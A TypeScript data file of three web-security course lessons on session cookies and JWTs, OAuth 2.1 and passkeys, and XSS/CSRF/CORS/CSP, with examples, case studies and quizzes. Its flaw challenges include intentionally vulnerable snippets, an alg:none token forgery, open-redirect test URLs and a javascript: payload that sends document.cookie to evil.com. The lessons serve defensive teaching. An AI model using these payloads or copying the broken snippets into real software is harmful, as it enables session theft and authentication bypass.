import type {SecurityModule} from './types'

export const authBrowserModules: SecurityModule[] = [
  {
    id: 'sessions-cookies-jwt',
    step: '04',
    track: 'auth-browser',
    trackLabel: 'Auth & Browsers',
    title: 'Sessions, Secure Cookies & JWTs',
    shortTitle: 'Sessions & JWTs',
    subtitle: 'Lock down browser cookies with HttpOnly, Secure, and SameSite, choose wisely between stateful sessions and short-lived JWTs, and dodge alg:none and localStorage pitfalls.',
    readTime: '12 min',
    paper: '#ece4ff',
    analogyTitle: 'A hotel keycard checked at reception vs. a signed VIP wristband',
    analogy: 'A server-side session cookie is a random opaque ID (`sid=9f2a…`): reception looks it up in Redis in 1 ms and can cancel it instantly when you log out. A JWT is a tamper-evident signed wristband ("Alice · expires 3:15 PM"): any door guard can verify the signature offline, BUT once handed out you cannot revoke it early until it expires—so keep wristbands short-lived!',
    summary: 'Never treat a JWT as encrypted (its payload is plain Base64url!) and never store long-lived auth tokens in `localStorage` where any XSS script can steal them. For browser apps, **`HttpOnly; Secure; SameSite=Lax`** cookies remain the gold standard.',
    concepts: [
      {
        name: 'HttpOnly + Secure + SameSite',
        plain: 'Three cookie flags that block JS theft, HTTP eavesdropping, and most CSRF attacks.',
        detail: '`HttpOnly` hides the cookie from `document.cookie` (limiting XSS blast radius); `Secure` restricts it to HTTPS; `SameSite=Lax` stops cross-site POST forms from attaching it.',
        badge: 'Cookie flags',
      },
      {
        name: 'JWT = Signed, NOT Encrypted',
        plain: '`header.payload.signature` is just Base64url JSON plus a signature—anyone can decode the middle part!',
        detail: 'Never put passwords, SSNs, or secrets inside JWT claims. Always verify `alg` against an explicit server-side allowlist (never trust the header’s `alg` field!).',
        badge: 'RFC 7519',
      },
      {
        name: 'Short-Lived Access + Rotating Refresh Tokens',
        plain: 'If you use JWTs, expire access tokens in 5–15 minutes and rotate single-use refresh tokens in HttpOnly cookies.',
        detail: 'If an attacker steals and replays a previously used refresh token, the server detects reuse and immediately revokes the ENTIRE token family!',
        badge: '15m / rotate',
      },
      {
        name: 'Session Fixation Defense',
        plain: 'Always generate a brand-new random session ID immediately after login or privilege escalation.',
        detail: 'Prevents an attacker who planted a known session ID before login from hijacking the newly authenticated session.',
        badge: 'Regenerate ID',
      },
    ],
    examples: [
      {
        title: 'Hardened Session Cookie & Prefix (`__Host-`)',
        language: 'TypeScript',
        why: 'The `__Host-` browser cookie prefix cryptographically guarantees `Secure`, `Path=/`, and no `Domain` attribute (preventing subdomain cookie tossing).',
        code: `import crypto from 'node:crypto'

export function setSessionCookie(res: Response, sessionId: string) {
  // 256 bits of CSPRNG entropy (never sequential IDs!)
  const cookie = [
    \`__Host-sid=\${sessionId}\`,
    'HttpOnly',      // Invisible to document.cookie
    'Secure',        // HTTPS only
    'SameSite=Lax',  // Blocks cross-site POST/fetch CSRF while allowing top-level links
    'Path=/',        // Required for __Host- prefix
    'Max-Age=604800' // 7 days
  ].join('; ')
  res.headers.append('Set-Cookie', cookie)
}

export const newSessionId = () => crypto.randomBytes(32).toString('base64url')`,
      },
      {
        title: 'Strict JWT Verification (Explicit Algorithm, Issuer & Audience)',
        language: 'TypeScript',
        why: 'Prevents `alg: none` bypass, RS256→HS256 key confusion, and cross-service token replay.',
        code: `import {jwtVerify, type KeyLike} from 'jose'

export async function verifyAccessToken(token: string, publicKey: KeyLike) {
  const {payload} = await jwtVerify(token, publicKey, {
    algorithms: ['EdDSA'],           // NEVER omit or trust header.alg!
    issuer: 'https://auth.myapp.com',
    audience: 'api.myapp.com',
    clockTolerance: 5,               // 5s skew max
  })
  if (typeof payload.sub !== 'string') throw new Error('Missing sub claim')
  return payload
}`,
      },
    ],
    caseStudy: {
      title: 'Why Switching From `localStorage` JWTs to `HttpOnly` Cookies Cut Account Takeovers to Zero',
      context: 'A SPA stored 30-day JWT access tokens in `localStorage`. A compromised third-party analytics npm package injected a 6-line script that exfiltrated `localStorage.getItem("token")`.',
      numbers: ['30-day JWTs', 'localStorage exposed', '1 compromised script', '0 instant revoke'],
      bottleneck: 'Because the JWTs lived in `localStorage` with a 30-day expiry and no server revocation store, the attacker harvested thousands of tokens and could NOT be locked out without rotating the global signing key for every user.',
      architectureFix: [
        'Moved browser authentication to opaque Redis-backed `__Host-sid` `HttpOnly; Secure; SameSite=Lax` cookies.',
        'For mobile/API clients needing JWTs, dropped access token TTL to 10 minutes with single-use rotating refresh tokens stored in Redis.',
        'Added strict CSP + Subresource Integrity (SRI) on external scripts.',
      ],
      outcome: 'Third-party scripts can no longer read auth credentials, and compromised sessions can be revoked globally in <5 ms.',
    },
    flawChallenge: {
      title: 'The `jwt.decode()` & `alg: none` Authentication Bypass',
      brokenScenario: 'An API middleware decodes the Bearer JWT to read `userId` and `role`, assuming the token is trustworthy because it parses cleanly.',
      brokenSnippet: `function authMiddleware(req, res, next) {
  const token = req.headers.authorization?.split(' ')[1]
  // BUG: jwt.decode() ONLY Base64-decodes; it NEVER checks the signature!
  const payload = jwt.decode(token)
  req.user = {id: payload.sub, role: payload.role}
  next()
}`,
      hint: 'What happens if an attacker crafts `base64({"alg":"none"}).base64({"sub":"1","role":"admin"}).` and sends it?',
      whatBreaks: '`jwt.decode()` does zero cryptographic verification! Anyone can forge `{"role":"admin"}` in 5 seconds and take over any account in the system.',
      productionFix: `function authMiddleware(req, res, next) {
  const token = req.headers.authorization?.split(' ')[1]
  if (!token) return res.status(401).end()
  try {
    // Always use verify() with an explicit algorithms allowlist + issuer + audience
    const payload = jwt.verify(token, PUBLIC_KEY, {algorithms: ['ES256'], issuer: 'auth.app', audience: 'api.app'})
    req.user = {id: payload.sub, role: payload.role}
    next()
  } catch { return res.status(401).end() }
}`,
      takeaway: 'Never call `jwt.decode()` for authorization—always call `jwt.verify()` with an explicit `algorithms` allowlist, `issuer`, and `audience`.',
    },
    steps: [
      {title: 'Default to opaque server sessions for browser web apps', body: 'Redis/DB sessions give instant logout, instant permission updates, and tiny cookies.'},
      {title: 'Lock every auth cookie with `__Host-`, `HttpOnly`, `Secure`, `SameSite=Lax`', body: 'Never store session tokens or refresh tokens in `localStorage` or `sessionStorage`.'},
      {title: 'Pin `algorithms`, `iss`, and `aud` on every JWT verify', body: 'Also reject tokens missing `exp` and keep access token lifetime ≤ 15 minutes.'},
      {title: 'Rotate session IDs on login & password change', body: 'Invalidate all other sessions when a user changes or resets their password.'},
    ],
    tradeoffs: [
      {option: 'Stateful Session Cookie (Redis/DB)', bestFor: 'Standard web apps needing instant revocation, role changes, and simple logout', watchOut: 'Adds ~1 ms Redis lookup per request (trivial for 99% of apps).'},
      {option: 'Short-Lived JWT + Rotating Refresh', bestFor: 'Multi-service microservices, mobile/native apps, third-party OAuth APIs', watchOut: 'Cannot revoke an access token before `exp` without a denylist—keep TTL short.'},
      {option: 'SameSite=Strict vs. Lax', bestFor: '`Lax` works for normal apps (keeps login when arriving via email/external link); `Strict` for banking actions', watchOut: '`Strict` drops cookies when users click a link to your app from Slack or email.'},
    ],
    pitfalls: [
      'Calling `jwt.decode()` instead of `jwt.verify()`, or omitting the `algorithms` allowlist.',
      'Putting sensitive PII inside JWT payloads (Base64url is public encoding, not encryption).',
      'Forgetting `SameSite=None` requires `Secure`, and omitting `HttpOnly` leaves cookies wide open to XSS.',
    ],
    quizzes: [
      {
        question: 'Can a user or attacker read the JSON payload inside a standard signed JWT (`HS256` / `RS256`) without having the signing key?',
        choices: [
          'No, JWTs are encrypted with AES-256',
          'Yes—the header and payload are plain Base64url-encoded JSON; the signature only proves integrity, not confidentiality',
          'Only if the token is expired',
          'Only if `alg: none` is used',
        ],
        answer: 1,
        why: 'Standard JWS tokens are **signed**, not encrypted—never store secrets inside claims.',
      },
      {
        question: 'What does setting `HttpOnly` on a session cookie protect against?',
        choices: [
          'Blocking HTTPS connections',
          'Preventing client-side JavaScript (`document.cookie`) from reading and exfiltrating the cookie during an XSS attack',
          'Preventing SQL injection',
          'Stopping network packet sniffing on plain HTTP',
        ],
        answer: 1,
        why: '`HttpOnly` hides the cookie from JavaScript APIs while still letting the browser send it automatically on matching requests.',
      },
      {
        question: 'Why must JWT verification explicitly specify `algorithms: ["EdDSA"]` (or `["RS256"]`) on the server?',
        choices: [
          'To make Base64 decoding faster',
          'To stop `alg: none` and asymmetric-to-symmetric key-confusion attacks where an attacker forces HMAC verification using the server’s public key',
          'Because JWTs have no header',
          'To extend token expiration',
        ],
        answer: 1,
        why: 'Never let an untrusted token header dictate which cryptographic algorithm your server uses to verify it.',
      },
    ],
  },
  {
    id: 'oauth2-oidc-passkeys',
    step: '05',
    track: 'auth-browser',
    trackLabel: 'Auth & Browsers',
    title: 'OAuth 2.1, PKCE, OIDC & Passkeys (WebAuthn)',
    shortTitle: 'OAuth 2.1 & Passkeys',
    subtitle: 'Separate authentication (OIDC) from authorization (OAuth), protect every OAuth flow with PKCE + state, and eliminate phishing forever with origin-bound Passkeys.',
    readTime: '12 min',
    paper: '#ffe7db',
    analogyTitle: 'A valet parking key (OAuth) vs. a biometric passport tied to one embassy (Passkey)',
    analogy: 'OAuth 2 is a hotel valet key: it lets the valet start your car (scoped access token) without handing over your house keys or proving who you are. OpenID Connect adds an ID badge on top. A Passkey (WebAuthn) is a hardware key inside your phone/laptop that signs a login challenge **only for the exact real domain** (`github.com`)—even if you accidentally click `githuh.com`, your browser refuses to sign!',
    summary: 'OAuth 2.1 simplifies login security down to one golden rule: **Authorization Code + PKCE (`S256`)** everywhere (browser SPAs, mobile apps, and confidential backends). For primary user login, **Passkeys (WebAuthn/FIDO2)** kill credential stuffing, password reuse, and real-time phishing proxies completely.',
    concepts: [
      {
        name: 'OAuth 2.1 Authorization Code + PKCE',
        plain: 'Client invents a secret `code_verifier`, sends `SHA256(verifier)` up front, and proves possession when exchanging the auth `code`.',
        detail: 'Even if malware or a browser redirect intercepts the one-time authorization `code`, it is useless without the original `code_verifier` that never left the client!',
        badge: 'PKCE S256',
      },
      {
        name: 'State & Nonce CSRF Binding',
        plain: 'Bind an unpredictable random `state` to the browser’s session cookie before redirecting to Google/GitHub.',
        detail: 'Prevents **Login CSRF** (where an attacker tricks you into logging into the attacker’s account so you save your credit card or private searches into their profile).',
        badge: 'Login CSRF',
      },
      {
        name: 'OIDC ID Token vs. OAuth Access Token',
        plain: 'ID Token = "Who logged in?" (for YOUR app). Access Token = "What APIs can I call?" (for the Resource Server).',
        detail: 'Never use an OAuth Access Token as proof of user identity on your own backend—validate the signed OIDC `id_token` (`iss`, `aud`, `nonce`, `exp`).',
        badge: 'OIDC',
      },
      {
        name: 'Passkeys (WebAuthn / FIDO2)',
        plain: 'Asymmetric public-key login where the private key never leaves the device and signatures cryptographically include the exact origin.',
        detail: 'Unlike passwords or 6-digit SMS/TOTP codes (which phishing proxies forward in real time), a Passkey signature binds `origin = "https://real-bank.com"`—phishing sites cannot replay it!',
        badge: 'Phishing-proof',
      },
    ],
    examples: [
      {
        title: 'Generating PKCE Verifier & S256 Challenge (OAuth 2.1)',
        language: 'TypeScript',
        why: 'Required for all public OAuth clients (SPAs, mobile, CLI) and strongly recommended for confidential server clients too.',
        code: `import crypto from 'node:crypto'

export function createPkcePair() {
  // 32 random bytes -> 43-char base64url code_verifier (stays on client/session)
  const verifier = crypto.randomBytes(32).toString('base64url')
  // Send only the SHA-256 challenge on the /authorize redirect
  const challenge = crypto.createHash('sha256').update(verifier).digest('base64url')
  const state = crypto.randomBytes(16).toString('base64url')
  return {verifier, challenge, method: 'S256' as const, state}
}`,
      },
      {
        title: 'Strict OAuth Callback Validation (Prevent Open Redirect & Login CSRF)',
        language: 'TypeScript',
        why: 'Verifies exact `state` match, exchanges code + PKCE `code_verifier`, and blocks untrusted `returnTo` redirects.',
        code: `export async function handleOAuthCallback(url: URL, session: {state: string, verifier: string}) {
  const code = url.searchParams.get('code')
  const state = url.searchParams.get('state')

  // 1. Constant-time state verification stops Login CSRF
  if (!code || !state || state !== session.state) {
    throw new Error('Invalid OAuth state')
  }

  // 2. Exchange one-time code + secret PKCE verifier at token endpoint
  const res = await fetch('https://idp.example.com/oauth/token', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: new URLSearchParams({
      grant_type: 'authorization_code',
      code,
      code_verifier: session.verifier,
      redirect_uri: 'https://app.example.com/auth/callback', // exact pre-registered URI!
      client_id: process.env.OAUTH_CLIENT_ID!,
    }),
  })
  if (!res.ok) throw new Error('Token exchange failed')
  return res.json()
}`,
      },
    ],
    caseStudy: {
      title: 'Eliminating Phishing & SIM-Swap Takeovers by Rolling Out Passkeys',
      context: 'An engineering company using passwords + SMS/TOTP 2FA was hit by an Adversary-in-the-Middle (AiTM) phishing proxy that captured both passwords AND live 6-digit OTPs in real time.',
      numbers: ['12,000 employees', 'AiTM beat TOTP 2FA', 'Passkeys + WebAuthn', '0 phishing takeovers'],
      bottleneck: 'SMS and 6-digit TOTP codes are just numbers a user types into a box—a reverse-proxy phishing site (`sso-company.co`) simply forwards the code to the real login page and steals the resulting session cookie.',
      architectureFix: [
        'Deployed WebAuthn Passkeys (Touch ID, Face ID, Windows Hello, YubiKey) bound strictly to `rpId: "company.com"`.',
        'Required single-use server challenges (`32` random bytes, 60-second TTL) stored in Redis and deleted on verification to block replays.',
        'Retired legacy OAuth Implicit Flow (`response_type=token`) across all SPAs in favor of Authorization Code + PKCE (`S256`).',
      ],
      outcome: 'Zero employee account takeovers from phishing campaigns over the next 24 months, while average sign-in time dropped from 18 seconds to 2 seconds.',
    },
    flawChallenge: {
      title: 'The Wildcard `redirect_uri` Token Theft',
      brokenScenario: 'An authorization server validates `redirect_uri` using `.startsWith("https://app.com")` to "conveniently" allow dynamic subpaths.',
      brokenSnippet: `// Authorization server check:
if (!redirectUri.startsWith('https://app.com')) {
  return res.status(400).send('Bad redirect_uri')
}`,
      hint: 'Test `https://app.com.evil.net/steal` or `https://app.com/open-redirect?next=https://evil.net` against `.startsWith()`!',
      whatBreaks: '`"https://app.com.evil.net/steal".startsWith("https://app.com")` returns `true`! The OAuth provider happily redirects the victim’s live authorization `code` straight to the attacker’s domain!',
      productionFix: `// Enforce EXACT string match against a pre-registered allowlist of redirect URIs
const ALLOWED_REDIRECTS = new Set([
  'https://app.com/auth/callback',
  'https://staging.app.com/auth/callback',
])
if (!ALLOWED_REDIRECTS.has(redirectUri)) {
  return res.status(400).send('Unregistered redirect_uri')
}`,
      takeaway: 'OAuth `redirect_uri` validation MUST use **exact string matching** against a pre-registered allowlist—never prefix, regex, or wildcard host matching.',
    },
    steps: [
      {title: 'Use Authorization Code + PKCE (`S256`) everywhere', body: 'Ban the deprecated Implicit Flow (`#access_token=...` in URL fragments) and Resource Owner Password Grant.'},
      {title: 'Validate `state`, `nonce`, and exact `redirect_uri`', body: 'Bind `state` and `verifier` to an `HttpOnly` session cookie before redirecting.'},
      {title: 'Verify Passkey `origin`, `rpIdHash`, and single-use `challenge`', body: 'Delete the challenge from Redis immediately after one verification attempt.'},
      {title: 'Offer Passkeys alongside recovery options', body: 'Pair synced Passkeys (iCloud/Google Password Manager) with backup recovery codes so users never get locked out.'},
    ],
    tradeoffs: [
      {option: 'Passkeys (WebAuthn)', bestFor: 'Phishing-proof primary sign-in with fastest UX (biometrics)', watchOut: 'Requires clear multi-device/recovery flow for users switching ecosystems.'},
      {option: 'OAuth 2.1 + PKCE (BFF Pattern)', bestFor: 'SPAs calling APIs—Backend-for-Frontend holds tokens server-side and issues `HttpOnly` cookies', watchOut: 'Requires a tiny thin server/edge proxy rather than pure static hosting.'},
      {option: 'TOTP Authenticator App vs. SMS', bestFor: 'Secondary MFA fallback where Passkeys aren’t available yet', watchOut: 'Both SMS (SIM swap) and TOTP (AiTM proxy) remain phishable compared to WebAuthn.'},
    ],
    pitfalls: [
      'Skipping `state` verification on OAuth callbacks (exposes users to Login CSRF).',
      'Using `startsWith` or regex for `redirect_uri` validation (allows `https://app.com.evil.com`).',
      'Reusing WebAuthn challenges instead of generating a fresh single-use random challenge per ceremony.',
    ],
    quizzes: [
      {
        question: 'What attack does **PKCE (`code_verifier` + `S256` challenge)** neutralize in OAuth 2.1?',
        choices: [
          'SQL injection',
          'Authorization code interception—an attacker who steals the `code` from a redirect cannot exchange it without the secret `code_verifier`',
          'Password brute forcing',
          'DNS spoofing',
        ],
        answer: 1,
        why: 'The token endpoint hashes the submitted `code_verifier` and checks that it matches the `code_challenge` sent at the start of the flow.',
      },
      {
        question: 'Why are **Passkeys (WebAuthn)** resistant to real-time phishing websites whereas 6-digit TOTP codes are not?',
        choices: [
          'Passkeys are 12 digits long',
          'The browser cryptographically binds the real page origin (`https://...`) into the signed assertion, so a lookalike domain cannot trigger or replay a valid signature',
          'Passkeys send an SMS confirmation',
          'Passkeys don’t use HTTPS',
        ],
        answer: 1,
        why: 'Because the browser—not the human—checks and signs the exact domain origin, lookalike domains fail automatically.',
      },
      {
        question: 'Why did OAuth 2.1 officially deprecate the **Implicit Flow** (`response_type=token`)?',
        choices: [
          'It was too slow',
          'It exposed raw access tokens directly in browser URLs, history, logs, and referrer headers with no PKCE binding',
          'It required Passkeys',
          'It only worked on mobile',
        ],
        answer: 1,
        why: 'Authorization Code + PKCE replaces Implicit Flow safely for all browser and mobile apps.',
      },
    ],
  },
  {
    id: 'xss-csrf-cors-csp',
    step: '06',
    track: 'auth-browser',
    trackLabel: 'Auth & Browsers',
    title: 'XSS, CSRF, CORS & Content Security Policy',
    shortTitle: 'XSS, CSRF & CSP',
    subtitle: 'Understand the browser’s Same-Origin Policy, stop XSS with contextual encoding + strict nonce CSP, block CSRF with SameSite + tokens, and configure CORS safely.',
    readTime: '13 min',
    paper: '#e3f4ff',
    analogyTitle: 'Uninvited script inside your house (XSS) vs. forged mail from next door (CSRF)',
    analogy: 'Think of the browser Same-Origin Policy as high fences between houses (`scheme + host + port`). **XSS** is smuggling an attacker’s script INSIDE your own house—once inside, it can read your DOM and act as you. **CSRF** is a neighbor tricking your browser into mailing a signed check (carrying your cookies) to your bank. **CORS** is the guest list deciding which neighbor houses may read your server’s reply.',
    summary: 'Browser security rests on **Origin Isolation**. Stop XSS by separating text from HTML (`textContent`, React escaping, DOMPurify) + **nonce-based CSP**; stop CSRF with **`SameSite=Lax` + CSRF tokens**; and never misconfigure CORS to reflect arbitrary origins alongside `Access-Control-Allow-Credentials: true`.',
    concepts: [
      {
        name: 'XSS (Stored, Reflected & DOM)',
        plain: 'Untrusted data interpreted as executable HTML/JavaScript inside your origin.',
        detail: 'Auto-escaping templates (`React {val}`, `textContent`) stop 95% of XSS—watch out for the sharp edges: `dangerouslySetInnerHTML`, `innerHTML`, and `href={userUrl}` (`javascript:alert(1)`!).',
        badge: 'Encode + URL check',
      },
      {
        name: 'Strict Nonce-Based CSP',
        plain: 'Defense-in-depth header: `script-src \'nonce-RAND\' \'strict-dynamic\'` blocks injected inline `<script>` tags.',
        detail: 'Even if an XSS bug slips into your HTML, the browser refuses to execute any `<script>` lacking that response’s fresh unguessable nonce.',
        badge: 'CSP Level 3',
      },
      {
        name: 'CSRF & SameSite Cookies',
        plain: 'Browsers attach cookies automatically on cross-site requests unless restricted by `SameSite` or verified via custom header/token.',
        detail: 'Never mutate state on `GET` requests! Combine `SameSite=Lax` cookies with a double-submit / synchronizer CSRF token (or `Sec-Fetch-Site: same-origin` check).',
        badge: 'SameSite + Token',
      },
      {
        name: 'CORS Is NOT a Firewall',
        plain: 'CORS only tells the browser whether JS on Origin B may READ responses from Origin A.',
        detail: 'CORS does NOT stop `curl` or server-to-server calls, and reflecting `req.headers.origin` with `Access-Control-Allow-Credentials: true` hands every website on Earth authenticated read access to your API!',
        badge: 'Allowlist only',
      },
    ],
    examples: [
      {
        title: 'Safe URL Validation & Strict Nonce CSP Header',
        language: 'TypeScript',
        why: 'Stops `javascript:` href XSS (which React does NOT block automatically!) and enforces a per-request script nonce.',
        code: `import crypto from 'node:crypto'

export function safeHref(raw: string): string {
  try {
    const u = new URL(raw, 'https://example.com')
    // Only allow http:, https:, mailto: — blocks javascript:, data:, vbscript:
    return ['http:', 'https:', 'mailto:'].includes(u.protocol) ? raw : '#'
  } catch {
    return '#'
  }
}

export function buildCspHeader(): {nonce: string, header: string} {
  const nonce = crypto.randomBytes(16).toString('base64')
  const header = [
    "default-src 'self'",
    \`script-src 'nonce-\${nonce}' 'strict-dynamic'\`,
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
  ].join('; ')
  return {nonce, header}
}`,
      },
      {
        title: 'Safe CORS Allowlist Middleware (With Credentials)',
        language: 'TypeScript',
        why: 'Checks `Origin` against an exact set and sets `Vary: Origin` so CDNs never cache the wrong origin header.',
        code: `const ALLOWED_ORIGINS = new Set([
  'https://codesketch.dev',
  'https://app.codesketch.dev',
])

export function applyCors(reqOrigin: string | undefined, resHeaders: Headers) {
  if (reqOrigin && ALLOWED_ORIGINS.has(reqOrigin)) {
    resHeaders.set('Access-Control-Allow-Origin', reqOrigin)
    resHeaders.set('Access-Control-Allow-Credentials', 'true')
    resHeaders.set('Vary', 'Origin') // Critical so CDNs don't poison cached responses!
  }
}`,
      },
    ],
    caseStudy: {
      title: 'How Reflecting `Origin` With `Allow-Credentials: true` Exposed Private User Emails',
      context: 'A SaaS API wanted both `app.acme.com` and `admin.acme.com` to call `api.acme.com` with session cookies.',
      numbers: ['1 line CORS bug', 'All origins trusted', 'Authenticated read', '0 XSS required'],
      bottleneck: 'Instead of an allowlist, the Express config used `cors({origin: true, credentials: true})`, which echoed back ANY incoming `Origin` header (`https://evil.com`) alongside `Access-Control-Allow-Credentials: true`.',
      architectureFix: [
        'Replaced `origin: true` with an explicit `ALLOWED_ORIGINS` Set checked by exact match.',
        'Added `Vary: Origin` to prevent CDN cross-origin cache poisoning.',
        'Verified `Sec-Fetch-Site` (`same-origin` / `same-site`) on sensitive state-changing endpoints.',
      ],
      outcome: 'Cross-origin authenticated reads from untrusted sites were blocked immediately by browsers across all endpoints.',
    },
    flawChallenge: {
      title: 'The `javascript:` Link XSS Inside a React Component',
      brokenScenario: 'A React profile card renders a user’s submitted website URL in an `<a>` tag, assuming React’s JSX escaping makes XSS impossible.',
      brokenSnippet: `// User saves profile.website = "javascript:fetch('https://evil.com/?c='+document.cookie)"
export function ProfileLink({website}: {website: string}) {
  return <a href={website}>Visit my website</a>
}`,
      hint: 'React escapes HTML text (`<script>`), but what happens when a user clicks an `<a href="javascript:...">` link?',
      whatBreaks: 'HTML entity escaping does NOT sanitize URL schemes! Clicking `<a href="javascript:...">` executes arbitrary JavaScript in your site’s origin (bypassing React’s text escaping completely).',
      productionFix: `export function ProfileLink({website}: {website: string}) {
  let safe = '#'
  try {
    const u = new URL(website)
    if (u.protocol === 'https:' || u.protocol === 'http:') safe = u.href
  } catch { /* invalid URL stays '#' */ }
  return <a href={safe} rel="noopener noreferrer">Visit my website</a>
}`,
      takeaway: 'Always validate user-supplied URLs by parsing with `new URL()` and explicitly allowing only `https:` / `http:` protocols.',
    },
    steps: [
      {title: 'Never build HTML via string concatenation', body: 'Use framework auto-escaping (`React`, `textContent`) and sanitize any rich HTML with `DOMPurify`.'},
      {title: 'Validate URL protocols on `href` and `src`', body: 'Explicitly allow `https:` and `http:`; reject `javascript:` and `data:`.'},
      {title: 'Ship a strict nonce CSP with `object-src \'none\'` and `frame-ancestors \'none\'`', body: 'Roll out with `Content-Security-Policy-Report-Only` first to catch legitimate scripts before enforcing.'},
      {title: 'Pair `SameSite=Lax` with CSRF tokens + exact CORS allowlists', body: 'Never reflect arbitrary `Origin` headers when `Access-Control-Allow-Credentials: true` is set.'},
    ],
    tradeoffs: [
      {option: 'Nonce CSP + `strict-dynamic`', bestFor: 'Modern SSR apps—strongest XSS defense without brittle domain allowlists', watchOut: 'Requires generating a fresh nonce per HTML response (cannot serve static cached HTML without edge injection).'},
      {option: 'SameSite=Lax vs. CSRF Token', bestFor: 'Together they provide defense-in-depth across legacy browsers and same-site subdomains', watchOut: 'A compromised sibling subdomain (`blog.app.com`) is still `same-site`—CSRF tokens close that gap.'},
      {option: 'DOMPurify Sanitization', bestFor: 'Rendering user-authored Markdown or rich text safely', watchOut: 'Keep DOMPurify updated and never sanitize on the server with regexes.'},
    ],
    pitfalls: [
      'Putting `\'unsafe-inline\'` inside `script-src` completely defeats CSP’s XSS protection.',
      'Thinking CORS protects your API from `curl` or malicious backends—CORS is enforced ONLY by browsers.',
      'Forgetting `Vary: Origin` when dynamically setting `Access-Control-Allow-Origin`, causing CDNs to serve the wrong origin header.',
    ],
    quizzes: [
      {
        question: 'Why is `cors({ origin: true, credentials: true })` (reflecting any `Origin` with credentials) a critical vulnerability?',
        choices: [
          'It breaks HTTPS',
          'It instructs browsers to let ANY malicious website make cookie-authenticated `fetch()` requests to your API and read the private response body',
          'It disables JSON parsing',
          'It exposes your database password',
        ],
        answer: 1,
        why: 'Reflecting arbitrary origins with `Allow-Credentials: true` completely disables the Same-Origin Policy’s read protection for logged-in users.',
      },
      {
        question: 'Which XSS vector is NOT prevented by React’s normal JSX text escaping?',
        choices: [
          'Rendering `{userComment}` inside a `<p>` tag',
          'Passing an unvalidated user string like `javascript:alert(1)` into `<a href={url}>`',
          'Rendering `{userName}` inside an `<h1>` tag',
          'Passing `{count}` into a `<span>`',
        ],
        answer: 1,
        why: 'JSX escapes `<` and `>`, which does nothing to stop `javascript:` URLs in `href` attributes—always allowlist `http:`/`https:`.',
      },
      {
        question: 'What does `frame-ancestors \'none\'` in a Content Security Policy prevent?',
        choices: [
          'SQL injection',
          'Clickjacking—stops malicious sites from embedding your app inside a hidden `<iframe>` to trick users into clicking buttons',
          'Cross-site scripting',
          'Brute-force logins',
        ],
        answer: 1,
        why: '`frame-ancestors` is the modern, flexible replacement for `X-Frame-Options: DENY` that prevents unauthorized framing.',
      },
    ],
  },
]
